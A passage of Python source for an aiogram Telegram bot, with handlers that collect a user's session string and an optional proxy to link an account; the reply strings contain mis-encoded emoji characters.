@router.message(AccountStates.waiting_for_session)
async def session_step(msg: types.Message, state: FSMContext):
    session_str = msg.text.strip(); uid = msg.from_user.id
    from services.accounts import check_duplicate_account_by_session
    if await check_duplicate_account_by_session(uid, session_str):
        await msg.answer("â Session already linked."); await state.clear(); return
    await state.update_data(session=session_str)
    await msg.answer(
        "ð Enter proxy (optional):\n<code>type:host:port:user:pass</code>\n\nSend <b>skip</b> to skip."
    )
    await state.set_state(AccountStates.waiting_for_proxy)

@router.message(AccountStates.waiting_for_proxy)
async def proxy_step(msg: types.Message, state: FSMContext):
    data = await state.get_data(); proxy = None
    if msg.text.strip().lower() != "skip":
        try:
            ptype,host,port,user,pw = msg.text.strip().split(":")
            proxy = {"type":ptype,"addr":host,"port":int(port),"username":user,"password":pw}
        except ValueError:
            await msg.answer("â ï¸ Invalid format. Try again or send <b>skip</b>:"); return
    await save_account(msg.from_user.id, data["session"], "unknown", "unknown", proxy=proxy)
    b = back_row()
    await msg.answer("â Account added!", reply_markup=b.as_markup())
    await state.clear()
    asyncio.create_task(_post_account_added(msg.bot, msg.from_user.id, data["session"], "unknown", "unknown"))

__all__ = ["router", "_refresh_bio_tag"]
